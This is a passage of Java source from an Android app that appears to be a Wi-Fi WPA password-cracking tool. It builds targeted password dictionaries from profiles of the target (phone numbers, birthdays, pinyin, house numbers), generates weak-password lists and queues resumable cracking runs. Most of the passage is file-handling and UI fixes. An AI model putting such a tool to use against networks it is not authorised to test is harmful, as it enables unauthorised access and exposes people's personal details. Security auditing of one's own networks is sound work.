            java.util.List<Candidate> fresh = new java.util.ArrayList<>(r.candidates.size());
            int skipped = 0;
            for (Candidate c : r.candidates) {
                if (tried.contains(c.password)) { skipped++; continue; }
                fresh.add(c);
            }
            // 名字要跟内容一致：这本现在主要是「画像 + 通用弱口令」，
            // 而 SSID 派生默认是关的，再叫「SSID 派生」会误导
            // 名字走 DerivedDicts：它同时负责「哪些是派生产物」的识别，
            // 名字规则一旦两处各写一遍，滚动清理就会认不出旧文件
            final String nm = io.github.wlmosv_png.wpaforge.audit.DerivedDicts
                    .targetedName(ssid, seeds.isEmpty() ? "" : seeds.fingerprint());

            /* 空结果**不得替换当前字典**（2026-12-04，P0）。
             *
             * 旧实现：fresh 为空也照常 applyDict(fresh, nm, "", SRC_PROFILE)，
             * 而 applyDict 对空列表走 clearDictionary() + DictSnapshotStore.clear()
             * —— 用户点一次「按目标派生」，界面报 OK，同时把原来那本可用字典
             * 连同持久化快照一起抹掉，紧接着「开始」被「字典为空」拦住。
             *
             * 真实触发场景：同一目标第二次点派生（候选指纹不变 → 全在 triedSet
             * 里 → 跳过 N 条 → fresh=0）。
             *
             * 同文件的 deriveForSsid（材料 SSID 派生）早就有这个守卫，
             * 两个派生入口行为相反 —— 现在统一。 */
            if (fresh.isEmpty()) {
                final int rawN = r.candidates.size();
                final int skipN0 = skipped;
                final String exp0 = r.explanation;
                ui.post(() -> {
                    deriving = false;
                    dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN,
                            L.s("派生结果为空，当前字典保持不变",
                                    "Derivation produced nothing; dictionary unchanged"),
                            L.f("预算 %d · 原始 %d 条 · 其中 %d 条本目标已试过",
                                    "budget %d \u00b7 %d raw \u00b7 %d already tried",
                                    Prefs.deriveBudget(this), rawN, skipN0)
                                    + (exp0.isEmpty() ? "" : "\n" + exp0));
                    Toast.makeText(this, L.s("派生结果为空，字典保持不变",
                            "Nothing derived; dictionary unchanged"),
                            Toast.LENGTH_LONG).show();
                });
                return;
            }

            // 含画像 → 私有目录
            final String path = saveDictToFile(fresh, nm, true);
            final int skipN = skipped;

            /* 落盘失败**不得**进入「有字典」状态（2026-12-04，P0）。
             *
             * saveDictToFile 有 4 条 return ""：空列表 / dir==null /
             * mkdirs 失败 / 写异常。旧实现调用方一个都不检查，
             * 于是得到「界面有字典、磁盘无文件」的合法状态；
             * 随后 startConnect 的 persistGeneratedDict 会拿
             * 「内置生成器.txt」这个固定名把派生候选写盘（名字全错），
             * 再下一次点内置生成器直接覆盖它。 */
            if (path == null || path.isEmpty()) {
                ui.post(() -> {
                    deriving = false;
                    dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL,
                            L.s("派生结果无法写入字典目录，当前字典保持不变",
                                    "Derived candidates could not be written; dictionary unchanged"),
                            L.s("请检查字典目录是否可写、剩余空间是否足够。",
                                    "Check that the dictionary directory is writable "
                                            + "and has free space."));
                    Toast.makeText(this, L.s("写入失败，字典保持不变",
                            "Write failed; dictionary unchanged"), Toast.LENGTH_LONG).show();
                });
                return;
            }

            ui.post(() -> {
                deriving = false;
                // 期间用户可能已经换了字典/目标：代际不一致就丢弃这次结果
                if (epochAtStart != dictEpoch) {
                    dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN,
                            L.s("派生完成但期间已切换字典，本次结果未应用",
                                    "Derivation finished after the dictionary changed; "
                                            + "result not applied"), "");
                    return;
                }
                applyUserDict(fresh, nm, path, SRC_PROFILE);
                dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK,
                        L.f("定向载荷就绪: %d 发", "Derived %d candidates", fresh.size()),
                        (skipN > 0
                                ? L.f("已跳过 %d 条本目标试过的候选",
                                      "%d already tried on this target, skipped", skipN)
                                : "")
                                + (r.explanation.isEmpty() ? "" : "\n" + r.explanation));
            });
          } catch (Throwable t) {
            ui.post(() -> {
                deriving = false;
                dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL,
                        L.s("派生失败，当前字典保持不变", "Derivation failed; dictionary unchanged"),
                        String.valueOf(t.getClass().getSimpleName()));
            });
          }
        }).start();
    }

    /** 内置生成器（通用词法），同样先落盘 */
    private void buildGenericDict() {
        buildGenericDict(false);
    }

    private void buildGenericDict(final boolean toAudit) {
        /* 1.9.114：开头不切跑法（生成在后台线程，可能失败/产出为空）。 */
        dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                L.s("正在编排通用载荷…", "Building built-in dictionary..."), null);
        new Thread(() -> {
            /* 默认走精简档（2026-12-05，产品反馈）。
             *
             * 旧实现恒用 quick()：336 条、按实测 5.8 秒/条要 32 分钟，
             * 而 95.8% 是 7 词根 × 20 后缀 × 2 大小写的机械膨胀
             * （124 组仅大小写不同、37% 是九年铺满的年份）。
             * 用户的原话是「根本用不上」。
             *
             * lean() 127 条、约 12 分钟，classic 18 条经典弱口令与
             * numericPatterns / digitHighFreq 的数字结构族一条不砍。
             * quick() 原样保留 —— 它是老任务续跑重建的唯一依据。 */
            io.github.wlmosv_png.wpaforge.audit.DictGenerator g =
                    io.github.wlmosv_png.wpaforge.audit.DictGenerator.lean(200000);
            final java.util.List<Candidate> list = g.build();
            final String nm = io.github.wlmosv_png.wpaforge.audit.DerivedDicts.generatorName();
            final String stats = renderStats(g.stats());
            /* 空列表 / 落盘失败都不得替换当前字典（2026-12-04，与派生同一纪律）。
             * 旧实现无条件 applyDict —— 空列表会清空当前字典，
             * 落盘失败会进入"界面有字典、磁盘无文件"的状态。 */
            if (list.isEmpty()) {
                ui.post(() -> dictReport(toAudit,
                        io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN,
                        L.s("内置生成器产出为空，当前字典保持不变",
                                "Built-in generator produced nothing; dictionary unchanged"),
                        stats));
                return;
            }
            // 内置生成器：不含用户画像 → 可留在公共目录
            final String path = saveDictToFile(list, nm, false);
            if (path == null || path.isEmpty()) {
                ui.post(() -> dictReport(toAudit,
                        io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL,
                        L.s("内置字典无法写入，当前字典保持不变",
                                "Built-in dictionary could not be written; dictionary unchanged"),
                        L.s("请检查字典目录是否可写、剩余空间是否足够。",
                                "Check that the dictionary directory is writable "
                                        + "and has free space.")));
                return;
            }
            ui.post(() -> {
                applyUserDict(list, nm, path, SRC_GENERIC);
                dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK,
                        L.f("载荷编排完成: %d 发", "Generated %d entries", list.size()), stats);
            });
        }).start();
    }

    /**
     * 字典操作的结果写到哪：破解页走状态流，审计页走「字典操作」频道。
     *
     * <p>两边共用同一条派生实现，但**日志不串台** —— 在审计页点派生，
     * 结果就出现在审计页的字典频道里，不会跑到破解页的状态流上。
     */
    private void dictReport(boolean toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind,
                           String text, String detail) {
        if (toAudit) dictLine(kind, "", text, detail);
        else appendStream(text);
    }

    /** 把 origin->count 渲染成一行可读文本 */
    private static String renderStats(java.util.Map<String, Integer> m) {
        if (m == null || m.isEmpty()) return "";
        StringBuilder sb = new StringBuilder();
        for (java.util.Map.Entry<String, Integer> e : m.entrySet()) {
            if (sb.length() > 0) sb.append("  ·  ");
            sb.append(e.getKey()).append('=').append(e.getValue());
        }
        return sb.toString();
    }

    /**
     * 把候选写进 DictStore 目录，返回绝对路径。
     * 目录不可用或写入失败返回空串。
     */
    /**
     * 把候选列表写成字典文件。
     *
     * <h3>2026-12-04 三处修正（P0）</h3>
     *
     * <ol>
     *   <li><b>先写后删</b>：旧实现先 {@code purgeSameGroup} 删掉同组旧文件，
     *       再 {@code new FileOutputStream(out)} —— 写失败时旧文件已经没了、
     *       新文件是半截，磁盘上既没有旧内容也没有完整新内容。
     *       现在改成：先原子写成功，再清理旧产物。</li>
     *   <li><b>原子写</b>：旧实现用裸 {@code FileOutputStream}，写一半被杀
     *       会留下半本字典，{@code scan()} 仍把它当可用文件列出来。
     *       现在走 {@link io.github.wlmosv_png.wpaforge.audit.AtomicFileOp}
     *       （tmp + fsync + ATOMIC_MOVE + 非空校验）。</li>
     *   <li><b>失败可区分</b>：返回值仍是路径或空串（调用方契约不变），
     *       但空串的三种成因会写进日志，不再笼统吞掉。</li>
     * </ol>
     *
     * @return 落盘后的绝对路径；失败返回空串（调用方**必须**检查）
     */
    private String saveDictToFile(java.util.List<Candidate> list, String baseName) {
        return saveDictToFile(list, baseName, false);
    }

    /**
     * @param sensitive 是否含用户画像派生内容。
     *                  true → 写**应用私有目录**（其他应用读不到）；
     *                  false → 走 {@link io.github.wlmosv_png.wpaforge.audit.DictStore#defaultDir}
     *                  （内置表 / 用户自备字典，可留在公共目录方便用户自己放文件）
     *
     * <p>2026-12-04：这个参数是本次整改的核心之一。
     * 旧实现所有派生产物都写 {@code /sdcard/Download/WPAForge-dict} ——
     * 那是公共存储，等于把「画像展开后的候选」（手机号全号、拼音+生日、
     * 门牌组合）连同带 SSID 的文件名一起裸露出去，
     * 把 ProfileStore 的 Keystore 加密整体绕开。
     */
    private String saveDictToFile(java.util.List<Candidate> list, String baseName,
                                  boolean sensitive) {
        if (list == null || list.isEmpty()) return "";
        File dir = sensitive
                ? io.github.wlmosv_png.wpaforge.audit.DictStore.privateDir(this)
                : io.github.wlmosv_png.wpaforge.audit.DictStore.defaultDir(this);
        if (sensitive && !io.github.wlmosv_png.wpaforge.audit.DictStore.lastDirIsPrivate()) {
            android.util.Log.w("WPAForge",
                    "saveDictToFile: 私有目录不可写，含画像的派生产物已降级到公共目录");
            appendLog(L.s("警告：私有目录不可写，含线索的派生字典落在了公共目录。",
                    "Warning: private dir unavailable; the hint-derived dictionary "
                            + "was written to shared storage."));
        }
        if (dir == null) {
            android.util.Log.w("WPAForge", "saveDictToFile: 字典目录不可用");
            return "";
        }
        if (!dir.exists() && !dir.mkdirs()) {
            android.util.Log.w("WPAForge", "saveDictToFile: 目录创建失败");
            return "";
        }
        String safe = baseName.replaceAll(FNAME_BAD, "_");
        File out = new File(dir, safe + ".txt");

        // ① 先原子写（失败时目标文件保持原样，不留半截）
        io.github.wlmosv_png.wpaforge.audit.AtomicFileOp.Result r =
                io.github.wlmosv_png.wpaforge.audit.AtomicFileOp.writeAtomic(out,
                        stream -> {
                            java.io.BufferedWriter w = new java.io.BufferedWriter(
                                    new java.io.OutputStreamWriter(stream, "UTF-8"));
                            for (Candidate c : list) {
                                w.write(c.password);
                                w.write("\n");
                            }
                            w.flush();     // 不 close：流由 AtomicFileOp 负责关
                        },
                        io.github.wlmosv_png.wpaforge.audit.AtomicFileOp.nonEmpty());
        if (!r.ok()) {
            android.util.Log.w("WPAForge", "saveDictToFile 失败: " + r);
            return "";
        }

        // ② 写成功之后才清理同组旧产物
        purgeSameGroup(dir, safe + ".txt");
        return out.getAbsolutePath();
    }

    /**
     * 写新的派生产物之前，删掉**同一个目标**的旧产物。
     *
     * <p>用户的原话：「那玩意用一次就不用了，留着看起来很多，还很麻烦」。
     * 与其每次生成都多一份，不如让每个目标最多只留最新一份 ——
     * 从「跑 N 次攒 2N 份」变成「恒定 2 份」。
     *
     * <p>队列里排队 / 正在跑 / 暂停中的任务引用的文件**一律不删**：
     * 那些路径一消失，续跑的 offset 就对不上了。
     */
    private void purgeSameGroup(File dir, String newFileName) {
        java.util.List<File> olds =
                io.github.wlmosv_png.wpaforge.audit.DerivedDicts.sameGroup(dir, newFileName);
        if (olds.isEmpty()) return;
        java.util.Set<String> keep;
        try {
            keep = io.github.wlmosv_png.wpaforge.audit.DerivedDicts.protectedPaths(
                    io.github.wlmosv_png.wpaforge.audit.TaskQueue.load(this));
        } catch (Throwable t) {
            keep = new java.util.HashSet<>();   // 读不到队列 → 保守：不清
            appendLog(L.s("队列读取失败，跳过旧派生清理", "Queue unreadable, skipping cleanup"));
            return;
        }
        /* 改走回收站（2026-12-05，P0）。
         *
         * 旧实现裸 {@code f.delete()} —— 永久删除、不进回收站、无二次确认。
         * 真机实测已造成用户文件损失：一次「按目标派生」静默删掉了
         * 原有的 定向派生 · 2.4G-3 · 0c9d840e.txt（1233B），
         * 回收站里也没有，不可恢复。
         *
         * 用户的原始要求是「不要越攒越多」，不是「帮我销毁旧数据」。
         * 移入回收站同样让每个目标只剩一份在列表里，
         * 但误删还能捞回来。
         *
         * 注意：回收站是 dir 下的子目录，同一文件系统，renameTo 可行。
         * 若 renameTo 失败（跨文件系统 / 权限），**退回不删** ——
         * 宁可多留一份，也不能把用户的文件弄丢。
         */
        int n = 0;
        int failed = 0;
        for (File f : olds) {
            if (keep.contains(f.getAbsolutePath())) continue;
            if (io.github.wlmosv_png.wpaforge.audit.DictTrash.trash(dir, f) != null) n++;
            else failed++;
        }
        if (n > 0) {
            appendLog(L.s("已把 " + n + " 份同目标的旧派生字典移入回收站",
                    "Moved " + n + " stale derived dictionary(ies) to the recycle bin"));
        }
        if (failed > 0) {
            appendLog(L.s("有 " + failed + " 份旧派生字典无法移入回收站（已保留，未删除）",
                    failed + " stale derived dictionary(ies) could not be moved to the "
                            + "recycle bin (kept, not deleted)"));
        }
    }

    /** 统一入口：设为当前字典 + 刷新界面显示（来源代码见 SRC_*） */
    private void applyDict(java.util.List<Candidate> list, String name, String path) {
        applyDict(list, name, path, "");
    }

    /**
     * **用户主动换字典**的唯一入口（1.9.114）。
     *
     * <p>与 {@link #applyDict} 的区别只有一件事，但它是关键的一件事：
     * 应用成功后立刻完成**跑法交接**（{@link #adoptSingleDictMode}）——
     * 把本目标旧跑法的待办作废，让「继续」不再指向另一本字典。
     *
     * <h3>为什么用 dictEpoch 判断成功，而不是改 applyDict 的签名</h3>
     * {@code applyDict} 有 7 个调用点，其中恢复路径（重启后从快照还原）、
     * 清空路径都**不是**用户的换字典动作，绝不能在那些路径上作废旧任务。
     * 用「代际是否变化」判断，既不碰既有签名，也不会误伤非用户路径：
     * 只有 {@code applyDict} 真正走进成功分支时 {@code dictEpoch} 才会自增。
     */
    private void applyUserDict(java.util.List<Candidate> list, String name, String path,
                               String source) {
        /* 顺序很重要：**先交接，再应用**。
         *
         * 反过来做的话，applyDict 会看到队列里还挂着 PAUSED 的旧任务，
         * 于是弹「继续仍跑旧的」那句提示 —— 而紧接着我们就把旧任务作废了，
         * 用户刚读到的信息立刻失效。先交接，applyDict 看到的就是干净状态。 */
        final TaskQueue.Task old = liveQueueTaskForTarget(currentTargetKey());
        final int oldTried = old == null ? 0 : old.completedCount();
        final String oldName = (old == null || old.dictName == null) ? "" : old.dictName;

        adoptSingleDictMode(name);

        final long before = dictEpoch;
        applyDict(list, name, path, source);
        if (dictEpoch == before) return;   // 被拒（条数/指纹不自洽）—— 它自己已经报过

        /* 一条 Toast 说清**换跑法的完整结果**：
         *   ① 新的是哪本、多少条；
         *   ② 旧的怎么了（停下了什么、进度有没有白费）。
         * 分两条弹会互相覆盖，用户只能看到后一条。 */
        final String msg = (old != null && !oldName.isEmpty())
                ? L.f("已换成「%s」%d 条 · 旧的「%s」已停下，已试 %d 条保留",
                      "Now \"%s\" (%d) \u00b7 \"%s\" stopped, %d tried kept",
                      name, currentDict == null ? 0 : currentDict.size(), oldName, oldTried)
                : L.f("已换成「%s」%d 条", "Now \"%s\" (%d)",
                      name, currentDict == null ? 0 : currentDict.size());
        Toast.makeText(this, msg, Toast.LENGTH_LONG).show();
        appendStreamColored(msg, ACCENT);
    }

    /**
     * **当前字典的唯一写入口**。
     *
     * <p>1.9.44 起这里同时负责三件事，缺一件就会出现「界面显示 A、实际跑 B」：
     * <ol>
     *   <li>更新显示字段（名字 / 路径 / 来源 / 跳过条数）；</li>
     *   <li>更新**工作台快照**（{@link io.github.wlmosv_png.wpaforge.audit.AuditWorkflow}）——
     *       条数由候选列表本身算出，不接受任何"自报条数"；</li>
     *   <li>把快照**持久化**，让应用重开后仍能回答"上次用的是哪本字典"。</li>
     * </ol>
     * 传空列表时是显式「清空」，工作台与持久层一起清，不会留下半截状态。
     */
    private void applyDict(java.util.List<Candidate> list, String name, String path, String source) {
        boolean empty = list == null || list.isEmpty();
        final String nm = name == null ? "" : name;
        final String px = path == null ? "" : path;
        final String src = source == null ? "" : source;
        final java.util.List<Candidate> next =
                empty ? new java.util.ArrayList<Candidate>() : list;

        // **两边一起成功、或一起不动**：先让工作台接受（它会做「条数 ↔ 内容指纹」
        // 自洽校验）。原来先写 currentDict* 再 setDictionary，返回值被忽略 ——
        // setDictionary 拒绝时字段已是新值、快照还是旧的，于是"界面显示 A、
        // 执行层与结果卡是 B"，正是要根除的那类不一致。
        boolean accepted;
        io.github.wlmosv_png.wpaforge.audit.DictSnapshot snap;
        if (empty) {
            workbench.clearDictionary();
            snap = io.github.wlmosv_png.wpaforge.audit.DictSnapshot.none();
            accepted = true;
        } else {
            accepted = workbench.setDictionary(nm, src, px, next);
            snap = workbench.dictionary();
        }
        if (!accepted) {
            dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL, nm,
                    L.s("这本字典没能生效（条数与内容指纹不自洽），当前字典保持不变。",
                            "This dictionary was rejected (count vs fingerprint mismatch); "
                                    + "the current one is unchanged."), null);
            Toast.makeText(this, L.s("字典没能生效，当前字典保持不变",
                    "Dictionary rejected; current one unchanged"), Toast.LENGTH_LONG).show();
            return;
        }

        currentDict = next;
        currentDictName = nm;
        currentDictPath = px;
        currentDictSource = src;
        currentDictSkipped = empty ? 0 : countSkipped(currentDict);
        dictEpoch++;   // 任何一次成功替换都让"更早的异步请求"作废

        if (empty) {
            io.github.wlmosv_png.wpaforge.DictSnapshotStore.clear(this);
        } else {
            io.github.wlmosv_png.wpaforge.DictSnapshotStore.save(this, snap);
        }

        updateDictStatus();
        updateConnectDict();
        /* 换字典成功后的反馈必须是**一句话说清两件事**（1.9.100）：
         *   ① 新字典已生效；② 若队列里有暂停任务，它用的还是旧字典。
         * 真机实测：只弹「已应用 123 条」时，用户会以为点「继续」就跑新的。 */
        final io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task liveAfterApply =
                liveQueueTask();
        final boolean pausedOwnsOtherDict = !empty
                && liveAfterApply != null
                && liveAfterApply.state == io.github.wlmosv_png.wpaforge.audit
                        .TaskQueue.State.PAUSED
                && liveAfterApply.dictPath != null
                && !liveAfterApply.dictPath.isEmpty()
                && !liveAfterApply.dictPath.equals(px);
        Toast.makeText(this, empty
                        ? L.s("已清空当前字典", "Current dictionary cleared")
                        : pausedOwnsOtherDict
                            ? L.f("已应用 %d 条（「继续」仍跑暂存的「%s」，想用新字典点「开始破解」）",
                                  "Applied %d — Resume still runs \"%s\"; tap Start to use the new one",
                                  currentDict.size(),
                                  liveAfterApply.dictName == null ? "" : liveAfterApply.dictName)
                            : L.f("已应用 %d 条", "Applied %d entries", currentDict.size()),
                pausedOwnsOtherDict ? Toast.LENGTH_LONG : Toast.LENGTH_SHORT).show();
        /* 1.9.100（用户视角）：换了字典，但队列里那条暂停任务用的还是**旧字典**。
         *
         * 「继续」永远接着跑任务自己的字典（那是执行的真相）；
         * 界面却已经写着新字典 —— 不说清楚，用户会以为继续跑的是新字典。
         * 这里只提示、不改行为：想改用新字典就点「开始破解」（会另起一条任务）。
         */
        if (!empty) {
            final io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task liveTask = liveQueueTask();
            if (liveTask != null && liveTask.state == io.github.wlmosv_png.wpaforge.audit
                    .TaskQueue.State.PAUSED) {
                final String oldName = liveTask.dictName == null ? "" : liveTask.dictName;
                final boolean sameDict = px != null && !px.isEmpty()
                        && px.equals(liveTask.dictPath);
                if (!sameDict && !oldName.isEmpty()) {
                    appendStreamColored(L.s(
                                    "提示：暂停中的任务仍在用「" + oldName + "」（已试 "
                                            + liveTask.completedCount() + " 条）。"
                                            + "点「继续」接着跑它；想改用刚选的字典，点「开始破解」。",
                                    "Note: the paused task still uses \"" + oldName + "\" ("
                                            + liveTask.completedCount() + " tried). "
                                            + "Resume continues it; Start uses the new dictionary."),
                            ACCENT);
                }
            }
        }

        io.github.wlmosv_png.wpaforge.audit.DictSnapshot s = snap;
        dictLine(empty ? io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN
                       : io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK,
                s.empty() ? (currentDictName.isEmpty() ? "(unnamed)" : currentDictName) : s.name,
                empty ? L.s("已清空当前字典", "Current dictionary cleared")
                      : s.count + L.s(" 条候选 · 内容指纹 ", " entries \u00b7 content id ")
                        + s.fingerprint(),
                L.f("名称: %s\n来源: %s\n候选数: %d\n内容指纹: %s\n文件: %s\n文件指纹: %s",
                        "Name: %s\nSource: %s\nCandidates: %d\nContent id: %s\nFile: %s\nFile id: %s",
                        s.name.isEmpty() ? "\u2014" : s.name, sourceLabel(s.source), s.count,
                        s.fingerprint().isEmpty() ? "\u2014" : s.fingerprint(),
                        s.filePath.isEmpty() ? L.s("未落盘", "not on disk") : s.filePath,
                        s.fileId().isEmpty() ? "\u2014" : s.fileId()));
        renderAudit();
    }

    /** 从字典文件里挑一个加载 */
    private void showDictPicker() {
        /* 必须扫两个目录（2026-12-05，P1）。
         *
         * 旧实现只 scan(defaultDir) —— 那是公共目录 /sdcard/Download/WPAForge-dict。
         * 含画像的派生产物按设计写在**私有目录**（/data/data/.../WPAForge-dict），
         * 于是破解页的「选择字典」里根本看不到刚生成的那本定向字典，
         * 而字典管理页用 scanBoth 能看到 —— 两处列表不一致。
         *
         * 真机实测：管理页 17 本，破解页只列 15 本（缺的正是 2 本私有派生）。
         *
         * scanBoth 就是为此存在的（管理页已经在用），这里改用它。 */
        java.util.List<io.github.wlmosv_png.wpaforge.audit.DictStore.Entry> all =
                io.github.wlmosv_png.wpaforge.audit.DictStore.scanBoth(this);

        /* 准入过滤（2026-12-05 P0 整改 F-02）。
         *
         * 审计实测：usable() 全仓只被测试和统计分支引用，**没有任何执行路径调用它**。
         * 于是隔离的 03（78.8% 是英文词典词）照样出现在这个选择器里、照样能被选中跑完。
         *
         * 现在列表阶段就分两组：可执行的进「选择」，不可执行的只作说明展示 ——
         * 用户看得到它存在（不制造「我的文件丢了」的错觉），但点不进去。
         *
         * 注意：这只是**提前告知**，真正的拦截在 loadDictFile / startConnect /
         * CrackService.executeTask 各再查一次 —— UI 过滤永远不是唯一防线。 */
        final java.util.List<io.github.wlmosv_png.wpaforge.audit.DictStore.Entry> entries =
                new java.util.ArrayList<>();
        final java.util.List<String> blockedNotes = new java.util.ArrayList<>();
        final io.github.wlmosv_png.wpaforge.audit.AssetStore store =
                io.github.wlmosv_png.wpaforge.audit.AssetStore.load(
                        io.github.wlmosv_png.wpaforge.audit.AssetStore.fileFor(getFilesDir()));
        for (io.github.wlmosv_png.wpaforge.audit.DictStore.Entry e : all) {
            io.github.wlmosv_png.wpaforge.audit.DictAdmission.Decision d =
                    io.github.wlmosv_png.wpaforge.audit.DictAdmission.check(e, store);
            if (d.allowed) {
                entries.add(e);
            } else {
                blockedNotes.add(e.name + "  —  " + d.reason);
            }
        }

        if (entries.isEmpty()) {
            // 只说一句「请先去字典管理」是没用的 —— 用户下一句就是"在哪"。
            // 直接把入口摆进弹窗。
            StringBuilder body = new StringBuilder();
            body.append(L.s("当前字典目录里没有可用的字典文件。\n"
                            + "可以去字典管理新建一份、从手机导入一份 txt，"
                            + "或加载内置字典。",
                    "There is no usable dictionary file in the dictionary folder.\n"
                            + "Create one in dictionary management, import a .txt from the "
                            + "device, or load a built-in list."));
            if (!blockedNotes.isEmpty()) {
                body.append("\n\n").append(L.s(
                        "以下 " + blockedNotes.size() + " 本存在但不可用：\n",
                        blockedNotes.size() + " dictionary(ies) exist but are not usable:\n"));
                for (String n : blockedNotes) body.append("· ").append(n).append('\n');
            }
            io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                    new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                            L.s("还没有可用字典", "No usable dictionaries yet"),
                            body.toString());
            d.addItem(L.s("打开字典管理", "Open dictionary management"),
                    dd -> openDictManager());
            d.addItem(L.s("内置生成器（快速造一本）", "Built-in generator (quick)"),
                    dd -> buildGenericDictFromAudit());
            d.setNegative(L.s("取消", "Cancel"), null);
            d.show();
            return;
        }
        final String[] labels = new String[entries.size()];
        for (int i = 0; i < entries.size(); i++) {
            io.github.wlmosv_png.wpaforge.audit.DictStore.Entry e = entries.get(i);
            labels[i] = e.name + "   " + e.sizeLabel()
                    + (e.isRule ? L.s("  [规则]", "  [rule]") : "");
        }
        // 用系统 AlertDialog：NetDialog 在切 Tab 后偶发不显示（层级问题），
        // 系统弹窗永远在最上层，不会出现「点了没反应」。
        final io.github.wlmosv_png.wpaforge.audit.DictStore.Entry[] arr =
                entries.toArray(new io.github.wlmosv_png.wpaforge.audit.DictStore.Entry[0]);
        io.github.wlmosv_png.wpaforge.ui.NetDialog dlg =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.f("选择字典（共 %d 个）", "Pick a dictionary (%d)", entries.size()),
                        blockedNotes.isEmpty() ? null
                                : L.s(blockedNotes.size() + " 本已隔离/归档/为空，未列出。"
                                        + "可在「字典管理」查看原因。",
                                blockedNotes.size() + " dictionary(ies) are quarantined, "
                                        + "archived or empty and are not listed. "
                                        + "See Dictionary management for details."));
        for (int i = 0; i < arr.length; i++) {
            final int idx = i;
            dlg.addItem(labels[i], dd -> loadDictFile(arr[idx]));
        }
        dlg.setNegative(L.s("取消", "Cancel"), null);
        dlg.show();
    }

    /**
     * 加载一个字典文件为当前字典。
     *
     * 两处刻意的选择：
     *
     * 1. **捕获 Throwable 而不是 Exception。**
     *    大字典（如 48 万行的号码变形表）读满上限时会造出几十万个
     *    Candidate 对象，ColorOS 上会抛 OutOfMemoryError。
     *    Error 不是 Exception，catch(Exception) 拦不住 —— 它会直接
     *    杀掉进程，用户看到的就是「选了字典就闪退」。
     *
     * 2. **上限 120000，且被截断时如实告知。**
     *    按实测约 1 秒/条，20 万条要跑 55 小时，本身就不可用。
     *    宁可明说「已截断」，也不要静默吃掉后半截。
     */
    private static final int DICT_LOAD_LIMIT = 120000;

    /**
     * 选择多字典计划（破解页第二种模式）。
     *
     * <p>没有计划时明确提示「先去字典管理页建立」，并给一个直达入口；
     * 有计划时列出成员与顺序，用户点「用这个计划」即切换到计划模式 ——
     * 之后启动不再逐本选字典。
     */
    private void showPlanPicker() {
        io.github.wlmosv_png.wpaforge.audit.DictPlan plan =
                io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                        io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));

        if (plan.items.isEmpty()) {
            NetDialog d = new NetDialog(this, L.s("还没有多字典计划", "No plan yet"),
                    L.s("多字典计划需要在「字典管理」页里建立：\n把几本字典按顺序加进去、调好顺序，再回来这里选它。\n\n现在去建立吗？",
                            "A multi-dictionary plan is built in \"Dictionary management\": add several dictionaries in order, then come back to pick it here.\n\nOpen it now?"));
            d.setNegative(L.s("取消", "Cancel"), null);
            d.setPositive(L.s("去字典管理", "Open dictionary management"), dd -> {
                startActivity(new android.content.Intent(this, DictActivity.class));
            });
            d.show();
            return;
        }

        NetDialog d = new NetDialog(this, L.s("多字典计划", "Multi-dictionary plan"),
                L.f("共 %d 本 · %s · 当前第 %d 本",
                        "%d dictionaries · %s · now #%d",
                        plan.items.size(),
                        plan.autoAdvance ? L.s("自动连跑", "auto-advance") : L.s("单本停", "stop each"),
                        plan.displayIndex()));
        StringBuilder members = new StringBuilder();
        for (int i = 0; i < plan.items.size(); i++) {
            io.github.wlmosv_png.wpaforge.audit.DictPlan.Item it = plan.items.get(i);
            members.append(i + 1).append(". ").append(it.name);
            if (i == plan.index) members.append(L.s("  ← 当前", "  ← now"));
            if (i < plan.items.size() - 1) members.append("\n");
        }
        d.addHint(members.toString());
        d.addHint(L.s("计划模式：启动后按这个顺序一本接一本跑，命中即停。\n不再需要逐本选字典。",
                "Plan mode: runs these in order, one after another, stopping on a hit. No per-dictionary selection needed."));
        d.setNegative(L.s("取消", "Cancel"), null);
        if (plan.state.isTerminal()) {
            d.addHint(L.s("这个计划已经结束（" + io.github.wlmosv_png.wpaforge.audit.DictPlan
                            .stateLabel(plan.state) + "）。点「用这个计划」会重置进度重新开始；"
                            + "或在下面清理它。",
                    "This plan already finished. \"Use this plan\" resets and restarts it; "
                            + "or clear it below."));
        }
        d.setPositive(L.s("用这个计划", "Use this plan"), dd -> activatePlan(plan));
        d.show();
    }

    /**
     * 启用一份多字典计划（**唯一**把 {@code usePlanMode} 置真的入口）。
     *
     * <h3>为什么必须抽出来（1.9.113）</h3>
     * 1.9.112 把字典页那一行的点击改成「已建过 → 管理页」，而「用这个计划」
     * 只写在 {@link #showPlanPicker()} 里 —— 于是**死锁**：
     * <pre>
     *   建过计划 → 点行进管理页 → 管理页没有「用这个计划」 → 永远启用不了
     *   进 picker 的唯一条件却是 plan.items.isEmpty()  ← 建过就不成立
     * </pre>
     * 用户原话：「选择多字典之后 返回一看没有选中的状态」。
     * 他没有漏看：那个按钮在第 1.9.112 里根本到不了。
     *
     * <p>现在两个入口（picker 的「用这个计划」、管理页的「启用这份计划」）
     * 调同一个方法，行为完全一致：
     * <ol>
     *   <li>终态计划先 {@code resetProgress()}（成员与顺序保留，只清进度）；</li>
     *   <li>目标对齐到计划快照（triedSet 键、服务端目标一致性检查都靠它）；</li>
     *   <li>刷新字典卡 / 状态行 / 计划行 / 按钮态。</li>
     * </ol>
     */
    private void activatePlan(final io.github.wlmosv_png.wpaforge.audit.DictPlan plan) {
        if (plan == null || plan.items.isEmpty()) return;
        final boolean wasTerminal = plan.state.isTerminal();
        setPlanModeFlag(true);
